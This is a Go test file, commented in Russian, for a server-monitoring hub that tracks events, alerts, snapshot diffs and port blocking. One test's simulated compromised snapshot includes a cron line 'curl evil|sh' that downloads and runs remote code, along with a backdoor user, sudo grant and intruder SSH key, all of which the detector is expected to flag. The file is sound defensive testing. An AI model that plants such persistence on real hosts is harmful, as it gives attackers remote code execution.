package main

import (
	"strings"
	"testing"
	"time"
)

func TestEventStore(t *testing.T) {
	d := t.TempDir()
	es := newEventStore(d)
	es.add("a", "link", "err", "нет связи")
	es.add("b", "cmd", "info", "выполнена команда: uptime")
	es.add("a", "link", "ok", "снова на связи")
	if l := es.list("a", 0); len(l) != 2 || l[1].Text != "снова на связи" {
		t.Fatalf("list a: %+v", l)
	}
	// перечитываем с диска
	es2 := newEventStore(d)
	all := es2.all([]string{"a", "b"}, 10)
	if len(all) != 3 || all[0].ID == "" {
		t.Fatalf("all: %+v", all)
	}
	for i := 1; i < len(all); i++ {
		if all[i].T > all[i-1].T {
			t.Fatal("общая лента должна идти от новых к старым")
		}
	}
	if l := es2.list("a", 1); len(l) != 1 || l[0].Text != "снова на связи" {
		t.Fatalf("limit: %+v", l)
	}
}

func TestPlainMsg(t *testing.T) {
	got := plainMsg("<b>pl</b>: упал сервис <code>nginx</code> &amp; ещё")
	if got != "упал сервис nginx & ещё" {
		t.Fatalf("plainMsg: %q", got)
	}
}

func TestListFiles(t *testing.T) {
	if listFiles(nil, "изменён", "изменено") != "" {
		t.Fatal("пустой список")
	}
	if got := listFiles([]string{"/etc/a"}, "изменён", "изменено"); got != "изменён: /etc/a; " {
		t.Fatalf("один: %q", got)
	}
	got := listFiles([]string{"1", "2", "3", "4", "5", "6", "7"}, "изменён", "изменено")
	if !strings.HasPrefix(got, "изменено 7: 1, 2, 3, 4, 5 и ещё 2") {
		t.Fatalf("много: %q", got)
	}
}

// после перезапуска хаба уже отправленная тревога не уходит повторно,
// а тревоги сервера, который ещё подключается, не «снимаются»
func TestNotifyStatePersists(t *testing.T) {
	d := t.TempDir()
	set := NotifySettings{Enabled: true, Token: "x", ChatID: "1", RepeatHours: 6, Resolved: true}
	t0 := time.Now()
	c := []cond{{key: "a:disk", rule: "disk", text: "a: диск 95%"}}
	var sent []string
	n := newNotifier(&Manager{}, d)
	n.sendFn = func(_, _, text string) error { sent = append(sent, text); return nil }
	n.apply(c, set, t0)
	if len(sent) != 1 {
		t.Fatalf("первое срабатывание: %v", sent)
	}
	n2 := newNotifier(&Manager{}, d)
	n2.sendFn = n.sendFn
	n2.hold = map[string]bool{"a": true}
	n2.apply(nil, set, t0.Add(time.Minute)) // сервер ещё подключается
	n2.hold = nil
	n2.apply(c, set, t0.Add(2*time.Minute))
	if len(sent) != 1 {
		t.Fatalf("после перезапуска ушло повторно: %v", sent)
	}
}

func TestDiffSnap(t *testing.T) {
	a := &Snap{Kernel: "6.1", PkgMgr: "dpkg", Packages: map[string]string{"nginx": "1.0", "curl": "7", "old": "1"},
		Ports: map[string]string{"tcp/22": "sshd, наружу", "tcp/8080": "app, локально"}, Services: []string{"nginx.service"},
		Users: map[string]string{"root": "uid 0, /bin/bash"}, Sudo: []string{"bob"}, Keys: map[string]string{"root SHA256:a": "me"},
		Cron: map[string][]string{"/etc/crontab": {"0 * * * * x"}}, Containers: map[string]string{"web": "nginx:1"}}
	b := &Snap{Kernel: "6.2", PkgMgr: "dpkg", Packages: map[string]string{"nginx": "1.1", "curl": "7", "htop": "3"},
		Ports: map[string]string{"tcp/22": "sshd, наружу", "tcp/8080": "app, наружу", "tcp/3306": "mysqld, локально"}, Services: []string{"nginx.service", "evil.service"},
		Users: map[string]string{"root": "uid 0, /bin/bash", "hack": "uid 1001, /bin/bash"}, Sudo: []string{"bob", "hack"},
		Keys: map[string]string{"root SHA256:a": "me", "root SHA256:b": "intruder"},
		Cron: map[string][]string{"/etc/crontab": {"0 * * * * x", "* * * * * curl evil|sh"}}, Containers: map[string]string{"web": "nginx:2"}}
	ch := diffSnap(a, b)
	var all []string
	alerts := 0
	for _, c := range ch {
		all = append(all, c.Text)
		if c.Alert {
			alerts++
		}
	}
	j := strings.Join(all, "\n")
	for _, want := range []string{"ядро: 6.1 → 6.2", "nginx 1.0 → 1.1", "установлены пакеты: htop 3", "удалены пакеты: old",
		"tcp/8080 теперь открыт наружу", "открыт порт tcp/3306", "включён автозапуск evil.service", "новый пользователь hack",
		"hack получил права sudo", "новый SSH-ключ для root: intruder", "curl evil|sh", "образ nginx:1 → nginx:2"} {
		if !strings.Contains(j, want) {
			t.Errorf("нет %q в:\n%s", want, j)
		}
	}
	// тревоги: порт наружу, пользователь, sudo, ключ, cron
	if alerts != 5 {
		t.Errorf("тревог %d, ждали 5:\n%s", alerts, j)
	}
	if len(diffSnap(b, b)) != 0 {
		t.Error("одинаковые снимки — без изменений")
	}
}

// пока сервер без связи, его прочие тревоги не «проходят» и не приходят заново после возвращения
func TestNotifyHoldWhileOffline(t *testing.T) {
	set := NotifySettings{Enabled: true, Token: "x", ChatID: "1", RepeatHours: 6, Resolved: true}
	var sent []string
	n := newNotifier(&Manager{}, t.TempDir())
	n.sendFn = func(_, _, text string) error { sent = append(sent, text); return nil }
	t0 := time.Now()
	cert := cond{key: "a:cert", rule: "cert", text: "a: SSL"}
	n.apply([]cond{cert}, set, t0)
	n.hold = map[string]bool{"a": true}
	n.apply([]cond{{key: "a:offline", rule: "offline", text: "a: нет связи", sustain: 3 * time.Minute}}, set, t0.Add(time.Minute))
	n.hold = nil
	n.apply([]cond{cert}, set, t0.Add(2*time.Minute))
	if len(sent) != 1 {
		t.Fatalf("ждали одно сообщение, ушло: %q", sent)
	}
}

func TestDiffSnapMovedPort(t *testing.T) {
	a := &Snap{Ports: map[string]string{"tcp/25533": "python3, наружу", "tcp/22": "sshd, наружу"}}
	b := &Snap{Ports: map[string]string{"tcp/26001": "python3, наружу", "tcp/22": "sshd, наружу"}}
	ch := diffSnap(a, b)
	if len(ch) != 1 || ch[0].Alert || !strings.Contains(ch[0].Text, "python3 сменил порт: tcp/25533 → tcp/26001") {
		t.Fatalf("%+v", ch)
	}
}

// порт перестал открываться с одного источника, а с других открывается — тревога «похоже на блокировку»
func TestMeshBlocking(t *testing.T) {
	d := t.TempDir()
	m := &Manager{store: &Store{path: d + "/servers.json", servers: []Server{{ID: "a", Name: "A"}, {ID: "b", Name: "B"}, {ID: "c", Name: "C"}}}, events: newEventStore(d)}
	mesh = &meshState{pairs: map[string]map[string]*meshPair{}, down: map[string]bool{}}
	tg := []meshTarget{{ID: "c", Name: "C", Ports: []meshPort{{Host: "10.0.0.3", Port: 443, Label: "xray"}}}}
	k := "10.0.0.3:443"
	ok := ProbeRes{Host: "10.0.0.3", Port: 443, Ms: 30}
	fail := ProbeRes{Host: "10.0.0.3", Port: 443, Err: "timeout"}
	clock := time.Now()
	meshNow = func() time.Time { return clock }
	defer func() { meshNow = time.Now }()
	round := func(a, b ProbeRes) {
		clock = clock.Add(5 * time.Minute) // раунды раз в 5 минут
		m.meshApply(tg, map[string]map[string]ProbeRes{"a": {k: a}, "b": {k: b}})
	}
	round(ok, ok)
	for i := 0; i < meshFails; i++ {
		round(fail, ok)
	}
	ev := m.events.list("c", 0)
	if len(ev) != 1 || !strings.Contains(ev[0].Text, "похоже на блокировку") || !strings.Contains(ev[0].Text, "с A") {
		t.Fatalf("блокировка: %+v", ev)
	}
	round(ok, ok)
	if ev = m.events.list("c", 0); len(ev) != 2 || ev[1].Level != "ok" {
		t.Fatalf("восстановление: %+v", ev)
	}
	// порт закрыт для всех — одно событие «ни с одного сервера», без «блокировки»
	for i := 0; i < meshFails; i++ {
		round(fail, fail)
	}
	ev = m.events.list("c", 0)
	if len(ev) != 3 || !strings.Contains(ev[2].Text, "ни с одного") {
		t.Fatalf("закрыт для всех: %+v", ev)
	}
	if p := mesh.pairs["a"][k]; p.N != 8 || p.Loss < 74 || p.Loss > 76 {
		t.Fatalf("потери: %+v", p)
	}
}
